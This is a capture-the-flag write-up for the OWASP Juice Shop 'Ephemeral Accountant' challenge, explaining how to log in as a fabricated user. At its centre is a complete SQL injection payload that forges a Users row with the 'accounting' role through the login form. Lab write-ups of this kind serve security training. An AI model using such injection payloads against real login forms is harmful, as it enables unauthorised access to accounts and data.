# Challenge 54 Ephemeral Accountant

First use the login form to get the login request

![Login request](../Pic/4-star/54-LoginR.png)

For a ghost user, base on document https://www.ibm.com/docs/en/informix-servers/15.0.x?topic=statements-functions-in-select, SELECT command can create a constant so another SELECT command can access it. On challenge Database Schema, listed the Users table and all it column

![Users table](../Pic/3-star/39-userstable.png)

So payload is " ' UNION SELECT * FROM (SELECT 20 AS `id`, 'acc0unt4nt@juice-sh.op' AS `username`, 'acc0unt4nt@juice-sh.op' AS `email`, '12345' AS `password`, 'accounting' AS `role`, '123' AS `deluxeToken`, '1.2.3.4' AS `lastLoginIp`, 'default.svg' AS `profileImage`, '' AS `totpSecret`, 1 AS `isActive`, 12983283 AS `createdAt`, 133424 AS `updatedAt`, NULL AS `deletedAt`) AS tmp WHERE '1'='1';-- "

## Note: The role have to be accounting or something else related to Accountant because of the challenge, for id you need to use the id of a existing user

![Success](../Pic/4-star/54-Login.png)

Result

![Result](../Pic/4-star/54-Result.png)

